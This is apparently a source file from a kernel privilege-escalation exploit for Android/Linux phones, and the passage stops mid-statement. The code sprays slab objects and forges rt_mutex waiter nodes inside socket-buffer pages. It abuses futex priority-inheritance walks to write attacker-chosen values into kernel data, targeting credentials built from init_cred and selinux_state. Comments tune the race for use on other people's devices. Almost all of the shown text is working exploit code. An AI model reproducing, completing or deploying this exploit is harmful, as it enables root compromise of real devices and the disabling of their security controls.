#include "common.h"
#include "kernel/runtime_struct_offsets.h"

#include <algorithm>
#include <array>
#include <string_view>
#include "route/route_policy.hpp"
#include "session/exploit_session.hpp"
#include "support/native_resource.hpp"
#include "kernel/target.h"
#include "kernelsnitch/kernelsnitch.h"
#include "kernelsnitch/slab_order.h"
#include "kernelsnitch/stride_verify.h"

#include <sys/syscall.h>
#include <linux/hw_breakpoint.h>
#include <linux/perf_event.h>

/* Session aliases kept from the preprocessor era: the attack statements were
 * written with these short names, and references preserve every call site
 * without the macro. */
namespace {
    auto &ks = ghostlock::session::g_exploit_session.heap.snitch;
    auto &mm_objs_per_slab = ghostlock::session::g_exploit_session.heap.mm_objs_per_slab;
    auto &reclaim_sv = ghostlock::session::g_exploit_session.heap.current.reclaim.fd;
    auto &prepare_ctx = ghostlock::session::g_exploit_session.heap.prepare;
    auto &spray_ctx = ghostlock::session::g_exploit_session.heap.spray;
    auto &pre_ctx = ghostlock::session::g_exploit_session.heap.pre;
    auto &post_ctx = ghostlock::session::g_exploit_session.heap.post;
    auto &child_leak = ghostlock::session::g_exploit_session.heap.leak_child;

    /* The skb buffer is reallocated on every prepare pass, so the pointer is
     * read at each use instead of being bound once. */
    unsigned char *skb_buf() {
        return ghostlock::session::g_exploit_session.heap.skb_buffer.get();
    }

    /* One native process per run; the page path's leak votes on the mm_struct
     * slab order across this run's prepare calls. */
    ghostlock::kernelsnitch::SlabOrderVote g_slab_order_vote;

    /* Lab-only page-delivery probe (2026-12-02). A kernel-VA hardware write
     * breakpoint requires CAP_SYS_ADMIN (`hw_breakpoint_parse()`) and must be
     * CPU-wide (arm64 rejects a per-task EL1 breakpoint), so this is a
     * root-lab instrument, never a product path. It watches one payload word:
     * the reclaim send's copy into the skb frag fires it exactly when the frag
     * took the page we freed. See docs/analysis/kdp-umh-root-stage-plan.md
     * 2026-12-02 and external/port/kdp-carrier-insert-2026-12-01/
     * watchpoint-probe/. */
    struct LabPageWatch {
        int fds[16] = {};
        int count = 0;

        bool arm(uintptr_t addr, uint64_t len) {
            for (int cpu = 0; cpu < 16; cpu++) {
                struct perf_event_attr attr = {};
                attr.type = PERF_TYPE_BREAKPOINT;
                attr.size = sizeof(attr);
                attr.bp_type = HW_BREAKPOINT_W;
                attr.bp_addr = addr;
                attr.bp_len = len;
                attr.sample_period = 1;
                attr.exclude_kernel = 0;
                attr.exclude_user = 1;
                attr.exclude_hv = 1;
                const int fd = static_cast<int>(
                    syscall(__NR_perf_event_open, &attr, -1, cpu, -1, 0));
                if (fd >= 0) fds[count++] = fd;
            }
            return count > 0;
        }

        uint64_t hits() {
            uint64_t total = 0;
            for (int i = 0; i < count; i++) {
                uint64_t value = 0;
                if (read(fds[i], &value, sizeof(value)) ==
                    static_cast<ssize_t>(sizeof(value))) {
                    total += value;
                }
            }
            return total;
        }

        void disarm() {
            for (int i = 0; i < count; i++) close(fds[i]);
            count = 0;
        }
    };
} // namespace

namespace ghostlock::support {
    /* The KDP stage's carrier page plan. Armed by the stage just before
     * `prepare_good_kernel_page`; `prepare_skb_payload` writes the objects into
     * the payload page and the stage disarms after the page is prepared. */
    static CarrierPagePlan g_carrier_page;
    static bool g_page_route_forced = false;
    static bool g_prepared_page_armed = false;
    static bool g_parked_walk_armed = false;

    void arm_carrier_page(const CarrierPagePlan &plan) { g_carrier_page = plan; }

    void disarm_carrier_page() { g_carrier_page = CarrierPagePlan{}; }

    bool carrier_page_armed() { return g_carrier_page.active; }

    void arm_page_route() { g_page_route_forced = true; }

    void disarm_page_route() { g_page_route_forced = false; }

    bool page_route_forced() { return g_page_route_forced; }

    void arm_prepared_page() { g_prepared_page_armed = true; }

    void disarm_prepared_page() { g_prepared_page_armed = false; }

    bool prepared_page_armed() { return g_prepared_page_armed; }

    void arm_parked_walk() { g_parked_walk_armed = true; }

    void disarm_parked_walk() { g_parked_walk_armed = false; }

    bool parked_walk_armed() { return g_parked_walk_armed; }

    static int32_t g_route_wake_fd = -1;

    void publish_route_wake_fd(int32_t fd) { g_route_wake_fd = fd; }

    void route_wake_pselect() {
        const int32_t fd = g_route_wake_fd;
        if (fd < 0) {
            return;
        }
        /* Arm the timerfd the route is blocked on: it becomes readable at the
         * next tick, do_select sees a ready fd and the pselect returns. 1 ns
         * is the minimum the timerfd accepts. */
        struct itimerspec its{};
        its.it_value.tv_nsec = 1;
        (void) syscall(SYS_timerfd_settime, fd, 0, &its, nullptr);
    }

    static const profile::kernel_offsets *profile_values(void) {
        return session::g_exploit_session.profile.values();
    }

    static long long ms_since(const struct timespec *t0) {
        return static_cast<long long>(runtime_time::runtime_elapsed_ms(t0));
    }

    /* Persist stage-boundary diagnostics before a kernel panic or filesystem
     * rollback can discard buffered lines. Unsupported fsync targets are ignored. */
    void log_sync(void) {
        fflush(stdout);
        (void) fsync(STDOUT_FILENO);
    }

    [[noreturn]] void fail_stop_dirty_race(const char *reason,
                                           int32_t error_number) noexcept {
        pr_error("terminal dirty race: %s errno=%d; stopping native process\n",
                 reason ? reason : "unknown", error_number);
        log_sync();
        syscall(SYS_exit_group, 70);
        __builtin_unreachable();
    }

    void read_first_line(const char *path, char *buf, size_t len) {
        if (!len) {
            return;
        }
        snprintf(buf, len, "unreadable");
        support::UniqueFd fd(open(path, O_RDONLY | O_CLOEXEC));
        if (!fd.valid()) {
            return;
        }
        const ssize_t n = read(fd.get(), buf, len - 1);
        const int32_t saved_errno = errno;
        fd.reset();
        if (n <= 0) {
            errno = saved_errno;
            snprintf(buf, len, "unreadable");
            return;
        }
        buf[n] = 0;
        buf[strcspn(buf, "\r\n")] = 0;
    }

    void log_startup_context(void) {
        std::array < char, 256 > attr{};
        std::array < char, 32 > enforce{};
        std::array < char, 4096 > status{};
        std::array < char, 160 > limits{};
        std::array < char, 32 > panic_on_oops{};
        snprintf(limits.data(), limits.size(),
                 "NoNewPrivs=? Seccomp=? Seccomp_filters=?");
        read_first_line("/proc/self/attr/current", attr.data(), attr.size());
        read_first_line("/sys/fs/selinux/enforce", enforce.data(), enforce.size());
        /* The fact that decides whether an oops panics or wedges. */
        read_first_line("/proc/sys/kernel/panic_on_oops", panic_on_oops.data(),
                        panic_on_oops.size());
        support::UniqueFd fd(open("/proc/self/status", O_RDONLY | O_CLOEXEC));
        if (fd.valid()) {
            const ssize_t n = read(fd.get(), status.data(), status.size() - 1);
            if (n > 0) {
                status[static_cast<size_t>(n)] = 0;
                const std::array<const char *, 3> names = {
                    "NoNewPrivs:", "Seccomp:", "Seccomp_filters:"
                };
                std::array < std::array < char, 32 >, 3 > values = {
                    {
                        std::array < char, 32 >{"?"},
                        std::array < char, 32 >{"?"},
                        std::array < char, 32 >{"?"},
                    }
                };
                const std::string_view status_view(status.data(), static_cast<size_t>(n));
                for (size_t i = 0; i < names.size(); i++) {
                    const size_t at = status_view.find(names[i]);
                    if (at == std::string_view::npos) continue;
                    std::string_view rest =
                            status_view.substr(at + strlen(names[i]));
                    const size_t first = rest.find_first_not_of("\t ");
                    if (first == std::string_view::npos) {
                        values[i][0] = 0;
                        continue;
                    }
                    rest.remove_prefix(first);
                    size_t len = rest.find_first_of("\r\n");
                    if (len == std::string_view::npos) len = rest.size();
                    if (len >= values[i].size()) {
                        len = values[i].size() - 1;
                    }
                    memcpy(values[i].data(), rest.data(), len);
                    values[i][len] = 0;
                }
                snprintf(limits.data(), limits.size(), "NoNewPrivs=%s Seccomp=%s "
                         "Seccomp_filters=%s", values[0].data(), values[1].data(),
                         values[2].data());
            }
        }
        struct timespec boot;
        SYSCHK(clock_gettime(CLOCK_BOOTTIME, &boot));
        double boot_ms =
                static_cast<double>(boot.tv_sec) * 1000.0 + static_cast<double>(boot.tv_nsec) / 1e6;
        pr_success("startup context pid=%d uid=%u euid=%u gid=%u egid=%u "
                   "boot_ms=%.0f attr=%s enforce=%s\n",
                   getpid(), getuid(), geteuid(), getgid(), getegid(), boot_ms,
                   attr.data(), enforce.data());
        pr_success("startup limits pid=%d %s\n", getpid(), limits.data());
        pr_success("startup sysctl pid=%d panic_on_oops=%s\n", getpid(), panic_on_oops.data());
        pr_success("build config pid=%d label=%s slide=pselect main=pselect\n",
                   getpid(), kernel::BUILD_VARIANT_LABEL);
        pr_success("p0 profile pid=%d phys_offset=%016llx kernel_phys_load=%016llx "
                   "delta=%016llx slide_logger=%016llx bootid_data=%016llx "
                   "init_task=%016llx root_tg=%016llx sysctl_bootid=%016llx\n",
                   getpid(), (unsigned long long) session::g_exploit_session.addresses.phys_offset,
                   (unsigned long long) session::g_exploit_session.addresses.phys_load(),
                   (unsigned long long) (session::g_exploit_session.addresses.phys_load() -
                                         session::g_exploit_session.addresses.phys_offset),
                   (unsigned long long) ghostlock::profile::slide_nfulnl_logger(),
                   (unsigned long long) ghostlock::profile::slide_random_boot_id_data(),
                   (unsigned long long) ghostlock::profile::slide_init_task(),
                   (unsigned long long) ghostlock::profile::slide_root_task_group(),
                   (unsigned long long) ghostlock::profile::slide_sysctl_bootid());
    }

    /* Machine state at a stage boundary: how fast the cores are actually
     * running, how hot they are, how loaded the device is, and whether the
     * spray has memory to work with.
     *
     * Why this exists: the exploit's windows are tens of milliseconds wide, and
     * the tuning constants shipped in the profile were swept on one device in
     * one thermal state. A log pulled from someone else's phone can show WHICH
     * stage failed but not whether that phone was throttled, busy, or short of
     * memory -- which is the first thing to rule out when a stage simply does
     * not land. Nothing here was observable from a remote device before.
     *
     * Called only at stage boundaries, never inside a dance. This project has
     * already lost a session to an instrument that perturbed the thing it was
     * measuring (the heavy kprobe set), so the rule is: few calls, outside the
     * window. Every field degrades to the literal "unreadable" rather than
     * being dropped, so a value the platform refuses to expose reads as
     * missing rather than as normal -- the same convention log_startup_context
     * already uses for the SELinux enforce node. */
    void log_environment(const char *tag) {
        std::array<char, 32> online{};
        std::array<char, 16> load{};
        std::array<char, 24> batt{};
        std::array<char, 16> capacity{};
        std::array<char, 2048> meminfo{};
        read_first_line("/sys/devices/system/cpu/online", online.data(), online.size());
        read_first_line("/proc/loadavg", load.data(), load.size());
        read_first_line("/sys/class/power_supply/battery/status", batt.data(), batt.size());
        read_first_line("/sys/class/power_supply/battery/capacity", capacity.data(), capacity.size());

        long total_kb = -1;
        long avail_kb = -1;
        support::UniqueFd fd(open("/proc/meminfo", O_RDONLY | O_CLOEXEC));
        if (fd.valid()) {
            const ssize_t n = read(fd.get(), meminfo.data(), meminfo.size() - 1);
            if (n > 0) {
                meminfo[static_cast<size_t>(n)] = 0;
                const char *at = strstr(meminfo.data(), "MemTotal:");
                if (at) total_kb = strtol(at + strlen("MemTotal:"), nullptr, 10);
                at = strstr(meminfo.data(), "MemAvailable:");
                if (at) avail_kb = strtol(at + strlen("MemAvailable:"), nullptr, 10);
            }
        }
        pr_info("env[%s] cpu_online=%s load=%s mem_total_kb=%ld mem_avail_kb=%ld "
                "battery=%s/%s%%\n", tag, online.data(), load.data(), total_kb,
                avail_kb, batt.data(), capacity.data());

        /* Current frequency per CPU, in kHz. The race is pinned to two cores,
         * and a throttled cluster is the leading non-obvious reason a window is
         * missed -- but the node is vendor-gated on some builds, so unreadable
         * is itself a finding. */
        char freq[256] = {};
        for (int cpu = 0; cpu < 8; cpu++) {
            std::array<char, 64> path{};
            std::array<char, 24> value{};
            snprintf(path.data(), path.size(),
                     "/sys/devices/system/cpu/cpu%d/cpufreq/scaling_cur_freq", cpu);
            read_first_line(path.data(), value.data(), value.size());
            const size_t used = strlen(freq);
            if (used + 24 >= sizeof(freq)) break;
            snprintf(freq + used, sizeof(freq) - used, "%s%d=%s", used ? "," : "",
                     cpu, value.data());
        }
        pr_info("env[%s] freq_khz=%s\n", tag, freq);

        /* Only the zones that track the clusters the race runs on. Enumerating
         * by index instead fills the line with modem, antenna and mmwave
         * sensors -- this SoC puts them first -- and the buffer runs out before
         * reaching cpuss/gpuss, which are the ones that say whether the cores
         * were throttled. Matched by prefix because zone names differ per SoC;
         * the temperature node is only read for a zone that already matched, so
         * a non-matching zone costs one open, not two. */
        static const char *const kClusterZones[] = {
            "cpuss", "gpuss", "aoss", "cpu", "gpu", "soc", "pa"
        };
        char thermal[512] = {};
        size_t matched = 0;
        for (int zone = 0; zone < 32; zone++) {
            std::array<char, 64> path{};
            std::array<char, 48> type{};
            std::array<char, 16> temp{};
            snprintf(path.data(), path.size(),
                     "/sys/class/thermal/thermal_zone%d/type", zone);
            read_first_line(path.data(), type.data(), type.size());
            bool keep = false;
            for (const char *prefix : kClusterZones) {
                if (strncmp(type.data(), prefix, strlen(prefix)) == 0) {
                    keep = true;
                    break;
                }
            }
            if (!keep) continue;
            matched++;
            snprintf(path.data(), path.size(),
                     "/sys/class/thermal/thermal_zone%d/temp", zone);
            read_first_line(path.data(), temp.data(), temp.size());
            const size_t used = strlen(thermal);
            if (used + 64 >= sizeof(thermal)) break;
            snprintf(thermal + used, sizeof(thermal) - used, "%s%s=%s",
                     used ? "," : "", type.data(), temp.data());
        }
        pr_info("env[%s] thermal_zone_c=%s\n", tag,
                matched ? thermal : "none-matched");
    }

    void disable_rseq_for_thread(void) {
        return;
    }

    long futex_op(uint32_t *uaddr, int32_t op, uint32_t val,
                  const void *timeout_or_value, uint32_t *uaddr2,
                  uint32_t val3) {
        return syscall(SYS_futex, uaddr, op, val, timeout_or_value, uaddr2, val3);
    }

    static bool g_lab_skip_disarm = false;

    void lab_arm_skip_disarm(bool on) { g_lab_skip_disarm = on; }

    bool lab_skip_disarm() { return g_lab_skip_disarm; }

    long ghost_disarm(const char *why, int32_t *err_out) {
        /* "Owned by tid == getpid(), waiters": forces the blocking PI path, the
         * only one that rewrites task->pi_blocked_on. */
        uint32_t dummy_word = 0x80000000U | static_cast<uint32_t>(getpid());
        struct timespec expired = {.tv_sec = 0, .tv_nsec = 0};
        errno = 0;
        long ret = futex_op(&dummy_word, FUTEX_LOCK_PI, 0, &expired, nullptr, 0);
        const int32_t saved = errno;
        if (err_out) *err_out = saved;
        if (ret == 0) {
            /* Took the lock instead of blocking: nothing was cleared. Release
             * it so a later call is not blocked by this one. */
            (void) futex_op(&dummy_word, FUTEX_UNLOCK_PI, 0, nullptr, nullptr, 0);
            pr_warning("ghost disarm (%s) took the fast path; pi_blocked_on NOT cleared\n", why);
        } else if (saved != ETIMEDOUT) {
            pr_warning("ghost disarm (%s) ret=%ld errno=%d; not the timeout path\n",
                       why, ret, saved);
        }
        return ret;
    }

    long sched_setattr_tid(int32_t tid, int32_t nice_value) {
        kernel::local_sched_attr attr;
        memset(&attr, 0, sizeof(attr));
        attr.size = sizeof(attr);
        attr.sched_policy = 3; /* SCHED_BATCH — nice change triggers PI walk (pi=true) */
        attr.sched_nice = nice_value;
        errno = 0;
        long ret = syscall(274, tid, &attr, 0);
        if (ret != 0) {
            pr_error("sched_setattr(%d,BATCH,nice=%d) ret=%ld errno=%d\n", tid, nice_value, ret, errno);
        }
        return ret;
    }

    void init_p0_profile(void) {
        pr_info("p0 kernel_phys_load=%016llx delta=%016llx\n",
                (unsigned long long) session::g_exploit_session.addresses.phys_load(),
                (unsigned long long) (session::g_exploit_session.addresses.phys_load() -
                                      session::g_exploit_session.addresses.phys_offset));
    }

    void put64(unsigned char *p, size_t off, uint64_t value) {
        memcpy(p + off, &value, sizeof(value));
    }

    void put32(unsigned char *p, size_t off, uint32_t value) {
        memcpy(p + off, &value, sizeof(value));
    }

    static int32_t fill_profile_cred_copy(unsigned char *p, size_t off) {
        const profile::kernel_offsets *v = profile_values();
        if (!v || !v->credential.copy_size || v->credential.copy_size > kernel::ORDER3_SIZE) {
            pr_error("credential copy profile is incomplete\n");
            return 0;
        }
        /* Stage 3: a per-image usage width / security offset is authoritative
         * when present; otherwise the compiled 4-byte usage remains. */
        const uint32_t usage_size = v->credential.usage_size.value_or(sizeof(uint32_t));
        const bool security_out_of_range =
                v->credential.security_offset &&
                *v->credential.security_offset + sizeof(uint64_t) >
                        v->credential.copy_size;
        if ((usage_size != 4 && usage_size != 8) ||
            v->credential.usage_offset + usage_size > v->credential.copy_size ||
            security_out_of_range ||
            v->credential.caps_offset + v->credential.caps_count * sizeof(uint64_t) >
                    v->credential.copy_size) {
            pr_error("credential copy profile is incomplete\n");
            return 0;
        }
        unsigned char *c = p + off;
        memset(c, 0, v->credential.copy_size);
        if (usage_size >= sizeof(uint64_t)) {
            put64(c, v->credential.usage_offset, v->credential.usage_value);
        } else {
            put32(c, v->credential.usage_offset, v->credential.usage_value);
        }
        for (uint32_t i = 0; i < v->credential.caps_count; i++) {
            put64(c, v->credential.caps_offset + i * sizeof(uint64_t), v->credential.caps_value);
        }

        const std::array<uint32_t, 4> ref_offsets = {
            v->credential.ref0_offset, v->credential.ref1_offset,
            v->credential.ref2_offset, v->credential.ref3_offset,
        };
        const std::array<uint64_t, 4> ref_images = {
            v->credential.ref0_image, v->credential.ref1_image,
            v->credential.ref2_image, v->credential.ref3_image,
        };
        if (v->credential.ref_count > ref_offsets.size()) {
            pr_error("credential reference count %u exceeds the %zu slots\n",
                     v->credential.ref_count, ref_offsets.size());
            return 0;
        }
        for (size_t i = 0; i < v->credential.ref_count; i++) {
            if (ref_offsets[i] + sizeof(uint64_t) > v->credential.copy_size) {
                pr_error("credential reference %zu exceeds configured copy size\n", i);
                return 0;
            }
            put64(c, ref_offsets[i],
                  session::g_exploit_session.addresses.data_alias(ref_images[i]));
        }
        return 1;
    }

    pid_t clone_child(void) {
        pid_t child = static_cast<pid_t>(SYSCHK(syscall(SYS_clone, SIGCHLD, nullptr, nullptr, nullptr, 0)));
        if (child == 0) {
            SYSCHK(prctl(PR_SET_PDEATHSIG, SIGKILL));
            if (getppid() == 1) {
                _exit(0);
            }
            {
                const auto &cfg = config::runtime_config_snapshot();
                kernel::pin_to_core(static_cast<size_t>(
                        cfg.driver_cpu >= 0 ? cfg.driver_cpu : cfg.main_cpu));
            }
            for (;;) {
                pause();
            }
        }
        return child;
    }

    pid_t clone_leak_child(void) {
        pid_t child = static_cast<pid_t>(SYSCHK(syscall(SYS_clone, SIGCHLD, nullptr, nullptr, nullptr, 0)));
        if (child == 0) {
            ghostlock::kernelsnitch::context_find_collisions(ks);
            exit(0);
        }
        return child;
    }

    int32_t open_memfd(pid_t child) {
        std::array < char, 64 > path{};
        snprintf(path.data(), path.size(), "/proc/%d/mem", child);
        return SYSCHK(open(path.data(), O_RDONLY));
    }

    void kill_child(pid_t child) {
        if (child <= 0) {
            return;
        }
        SYSCHK(kill(child, SIGKILL));
        SYSCHK(waitpid(child, nullptr, 0));
    }

    void close_reclaim_sockets(void) {
        session::g_exploit_session.heap.current.destroy();
    }

    int32_t quarantine_reclaim_sockets(void) {
        return session::g_exploit_session.heap.current.move_to(session::g_exploit_session.heap.quarantine,
                                                               memory::PayloadPageState::Quarantined);
    }

    void release_quarantined_reclaim_sockets(void) {
        session::g_exploit_session.heap.quarantine.destroy();
    }

    Status stash_prebuilt_page(void) {
        return session::g_exploit_session.heap.current.move_to(session::g_exploit_session.heap.prebuilt,
                                                               memory::PayloadPageState::Prebuilt);
    }

    Status activate_prebuilt_page(void) {
        if (!session::g_exploit_session.heap.prebuilt.has_reclaim()) return false;
        close_reclaim_sockets();
        return session::g_exploit_session.heap.prebuilt.move_to(session::g_exploit_session.heap.current,
                                                                memory::PayloadPageState::Current);
    }

    void discard_prebuilt_page(void) {
        session::g_exploit_session.heap.prebuilt.destroy();
    }

    void cleanup_page_prepare_state(void) {
        memory::close_ctx_memfds(&prepare_ctx);
        memory::close_ctx_memfds(&spray_ctx);
        memory::close_ctx_memfds(&pre_ctx);
        memory::close_ctx_memfds(&post_ctx);
        if (session::g_exploit_session.heap.leak_memfd.get() > 0) {
            session::g_exploit_session.heap.leak_memfd.reset();
        }
        memory::free_ctx_storage(&prepare_ctx);
        memory::free_ctx_storage(&spray_ctx);
        memory::free_ctx_storage(&pre_ctx);
        memory::free_ctx_storage(&post_ctx);
        session::g_exploit_session.heap.skb_buffer.reset();
    }

    int32_t clone_memfd(void) {
        pid_t child = clone_child();
        int32_t fd = open_memfd(child);
        kill_child(child);
        return fd;
    }

    void prepare_ctxs(size_t partials) {
        /* The prepare pool is what consumes the mm cache's scattered free
         * slots before the spray, so the spray's killed objects sit in fresh,
         * exclusively-spray slabs (the ones that can be emptied and
         * discarded). The reference driver defaults PREPARE_SLABS=32; the
         * port had cut it to 8 because the page-free W1 never needed the page.
         * Lab knob: GHOSTLOCK_LAB_PREPARE_SLABS, 4..64. */
        size_t prepare_slabs = 8;
        if (const char *v = getenv("GHOSTLOCK_LAB_PREPARE_SLABS")) {
            const int requested = atoi(v);
            if (requested >= 4 && requested <= 64) {
                prepare_slabs = static_cast<size_t>(requested);
            }
        }
        prepare_ctx.childs.assign(prepare_slabs * mm_objs_per_slab, 0);
        prepare_ctx.memfds.assign(prepare_slabs * mm_objs_per_slab, 0);

        /* The spray slabs are the frees that move the mm cache's per-CPU
         * partial list towards a drain. The cache's cpu_partial for a 960-byte
         * object is 13, and only a full→partial transition freezes a slab, so
         * MM_PARTIALS must exceed it for the empty slab holding the leak to be
         * unfrozen to the node list (and then discarded) before the leak's own
         * free. Lab knob: GHOSTLOCK_LAB_MM_PARTIALS. */
        spray_ctx.childs.assign((1 + partials) * mm_objs_per_slab, 0);
        spray_ctx.memfds.assign((1 + partials) * mm_objs_per_slab, 0);

        pre_ctx.childs.assign(mm_objs_per_slab - 1, 0);
        pre_ctx.memfds.assign(mm_objs_per_slab - 1, 0);

        post_ctx.childs.assign(mm_objs_per_slab, 0);
        post_ctx.memfds.assign(mm_objs_per_slab, 0);
    }

    /* Page-free Stage 1/3: W1's value source. A document that states
     * `ghostlock.anchor.scratch` writes the scratch alias through the same
     * +0x100
     * construction the page value used, so W1's write is identical apart from
     * where its value comes from. Returns 0 when a stated scratch has no
     * direct-map alias: the caller must refuse rather than fall back to a page
     * the profile said not to use. `*out` stays 0 when the request is not W1's
     * shape or the profile states no scratch (the page path). */
    static int32_t w1_scratch_value(const memory::WriteRequest &request,
                                    uintptr_t *out) {
        *out = 0;
        if (request.mode != memory::WriteMode::Zero || !request.preserve_child) return 1;
        const std::optional<uint64_t> scratch_image =
                session::g_exploit_session.profile.w1_scratch_image();
        if (!scratch_image.has_value()) return 1;
        const uintptr_t scratch_va =
                kernel::KIMAGE_TEXT_BASE + static_cast<uintptr_t>(*scratch_image);
        const uintptr_t scratch_alias =
                session::g_exploit_session.addresses.data_alias(scratch_va);
        if (scratch_alias == 0) {
            pr_error("W1 scratch +0x%llx has no direct-map alias; refusing "
                     "the page value (absent would keep the page path)\n",
                     static_cast<unsigned long long>(*scratch_image));
            return 0;
        }
        *out = scratch_alias + 0x100;
        pr_info("w1_value_source=scratch image=+0x%llx alias=0x%llx "
                "value=0x%llx\n",
                static_cast<unsigned long long>(*scratch_image),
                static_cast<unsigned long long>(scratch_alias),
                static_cast<unsigned long long>(*out));
        return 1;
    }

    int32_t prepare_skb_payload(uintptr_t base, size_t slab_size, size_t send_size,
                                const memory::WriteRequest *request) {
        memset(skb_buf(), 0, send_size);

        const bool tcp_layout = route::route_capability(
            session::g_exploit_session.profile,
            [](auto policy) { return std::decay_t<decltype(policy)>::tcp_payload_layout; });
        long long payload_delta = tcp_layout ? 0 : kernel::SKB_DATA_DELTA;
        size_t chunk_bias = tcp_layout ? 0xe80 : static_cast<size_t>(kernel::SKB_FRAG_BIAS);
        size_t fake_task_off = tcp_layout ? kernel::TCP_FAKE_TASK_OFF : static_cast<size_t>(kernel::FAKE_TASK_OFF);

        uintptr_t payload_base = base + static_cast<uintptr_t>(payload_delta);

        (session::g_exploit_session.heap.current.fake_lock) = payload_base + kernel::LOCK_OFF;
        (session::g_exploit_session.heap.current.fake_w0) = payload_base + kernel::W0_OFF;
        (session::g_exploit_session.heap.current.fake_task) = payload_base + fake_task_off;
        uintptr_t default_fops = payload_base + kernel::FOPS_TABLE_OFF;
        uintptr_t credential_fops =
                payload_base + (tcp_layout ? kernel::TCP_CRED_COPY_OFF : kernel::CRED_COPY_OFF);
        /* Page-free Stage 1: W1's value source. A document that states
         * `ghostlock.anchor.scratch` writes the scratch alias through the same +0x100
         * construction as the page value; everything else on this page stays as
         * it was (the page is still prepared at this stage). */
        uintptr_t zero_value_override = 0;
        if (request && !w1_scratch_value(*request, &zero_value_override)) return 0;
        if (zero_value_override == 0 && request &&
            request->mode == memory::WriteMode::Zero && request->preserve_child) {
            pr_info("w1_value_source=page page=0x%zx value=0x%zx\n", base,
                    static_cast<size_t>(base + 0x100));
        }
        memory::PayloadWriteLayout write_layout = payload_write_layout(
            request, base, default_fops, credential_fops,
            session::g_exploit_session.addresses.
            data_alias(session::g_exploit_session.addresses.init_cred_image_addr()),
            zero_value_override);
        /* The KDP carrier insertion: the write's value is &C.list inside this
         * page, an address that exists only now that `base` is leaked. The
         * carrier plan is armed for exactly that write; the page fill below
         * reads this same layout, so the page waiter and the route's stack
         * stamp agree on the value, the target and the parent. */
        if (g_carrier_page.active && request &&
            request->mode == memory::WriteMode::Value && request->preserve_child) {
            write_layout.right =
                    base + static_cast<uintptr_t>(kCarrierCOff) +
                    static_cast<uintptr_t>(g_carrier_page.miscdevice_list);
            write_layout.left = request->target;
            write_layout.parent = request->target - 8;
        }
        (session::g_exploit_session.heap.current.fake_parent) = write_layout.parent;
        (session::g_exploit_session.heap.current.fake_right) = write_layout.right;
        (session::g_exploit_session.heap.current.fake_left) = write_layout.left;
        (session::g_exploit_session.heap.current.fake_fops) = write_layout.fops;

        uintptr_t write_pc = (session::g_exploit_session.heap.current.fake_parent);
        uintptr_t write_right = (session::g_exploit_session.heap.current.fake_right);
        uintptr_t write_left = (session::g_exploit_session.heap.current.fake_left);
        /* Direct-map aliases (data_addr) resolve to the same physical pages and are
         * dereferenceable on every SoC — the tcp route already uses ghostlock::profile::slide_init_task()
         * the same way for the on-stack waiter (upstream U01-D). */
        uint64_t waiter_task = ghostlock::profile::slide_init_task();
        uint64_t task_group = ghostlock::profile::slide_root_task_group();
        uint64_t pi_top_task = ghostlock::profile::slide_init_task();

        const profile::kernel_offsets *v = profile_values();
        int32_t compact = session::g_exploit_session.profile.has_compact_waiter();
        /* compact covers 5.10 (prio at +0x40) and 5.15/6.1 (wake_state at +0x40,
         * prio at +0x44) alike; only the profile's release can tell them apart. */
        const bool wake_state_layout =
                compact && session::g_exploit_session.profile.compact_waiter_has_wake_state();

        for (size_t chunk = 0; chunk + slab_size <= send_size; chunk += slab_size) {
            unsigned char *p = skb_buf() + chunk + chunk_bias;

            put32(p, kernel::LOCK_OFF + 0x00, 0);
            /* lock->waiters.rb_root.rb_node = NULL, rb_leftmost = the page waiter.
             *
             * The ROOT must be empty. rt_mutex_enqueue() (rtmutex.c:684) re-links the
             * stack waiter with an inlined `while (*link)` descent that starts at this
             * word, and walk+0x4f4..+0x5a4 — after the dequeue's rb_erase returns and
             * before the re-link's rb_insert_color — contains no other unbounded
             * construct, which is exactly where run J2 (19:47) stopped: `re`+`rer`
             * fired, then silence, no `ri` for root = fake_lock+0x08.
             *
             * Pointing the root at the page waiter made that descent walk into a node
             * whose child slots are attacker data; empty, `*link` is 0, the loop exits
             * on its first test and rb_link_node() installs the stack waiter as the
             * root with a NULL parent, so rb_insert_color() breaks immediately on its
             * `!parent` arm. rb_leftmost must still be a valid waiter pointer: [11]
             * feeds rb_first_cached() into rt_mutex_dequeue_pi(), and a NULL there
             * would dereference it. (Build G reached this state only transiently —
             * its stack-node erase was case 1 "no children", whose __rb_change_child
             * runs with parent == NULL and so NULLs this very word.) */
            put64(p, kernel::LOCK_OFF + 0x08, 0);
            put64(p, kernel::LOCK_OFF + 0x10, (session::g_exploit_session.heap.current.fake_w0));
            put64(p, kernel::LOCK_OFF + 0x18, (session::g_exploit_session.heap.current.fake_task) | 1);

            if (compact) {
                /* Words ride the erase relink: pc = value, rb_left = dest,
                 * rb_right = 0 or the one-child arm also clobbers *(value) with
                 * dest-8. Value 0 uses pc = dest-8 (stores 0 at *dest); pc = 0
                 * would leave the node parentless for enqueue_pi to trash
                 * fake_task. prio > 120 gates this erase. The relink's second
                 * write lands in *(value+8): cred image on W2, page rb_root at 0. */
                put64(p, kernel::W0_OFF + 0x00, 1); /* tree_entry.rb_parent_color */
                put64(p, kernel::W0_OFF + 0x08, 0); /* tree_entry.rb_right */
                put64(p, kernel::W0_OFF + 0x10, 0); /* tree_entry.rb_left */
                /* Page-waiter pi slot in the working CPH2521 reference's shape
                 * {pc = target-8, right = value, left = 0} (ghostlock-oneplus
                 * src/core/util.c:541, 558-560, 601-603). The 6.1 "left-only arm"
                 * {value, 0, target} that encode_compact_waiter() builds for
                 * preserve_child puts `target` — a kernel DATA address, e.g.
                 * selinux_state — into rb_left, so every inlined `while (*link)`
                 * descent and every rb_next() treats kernel data as an rb node.
                 * That is unbounded on the stack waiter (fixed by zeroing it) and
                 * on this page waiter still burned ~292 ms per walk and cost the
                 * write (run at 19:1x: no crash, "Write 1 failed").
                 * With left = 0 both walks stop at once and the erase still writes:
                 * __rb_change_child() with parent = pc = target-8 stores `right`
                 * (= the value) at *(target). The collateral store moves from
                 * *(value+8) to *(value+0) — init_cred's refcount, which the
                 * reference calls out as deliberate. */
                /* Left-only arm: its store is UNCONDITIONAL —
                 * WRITE_ONCE(rb_parent(left), pc) puts the value at *(target).
                 * The reference's {pc = target-8, right = value, left = 0} shape
                 * walks cleanly but stores through rb_change_child(), which only
                 * lands on *(target) when *(target) already equals the node; for us
                 * it went to *(target+8) and re-hung the walk (19:1x attempt 3).
                 * `left = target` is what the descents chase, so this node must be
                 * reached only by the erases below, never descended from. */
                /* The pi node carries the same triple as the route's stack stamp
                 * (waiter_tree_stamp), so whichever erase runs first performs the
                 * same write with the same collateral. */
                const memory::WaiterTreeStamp pi_stamp =
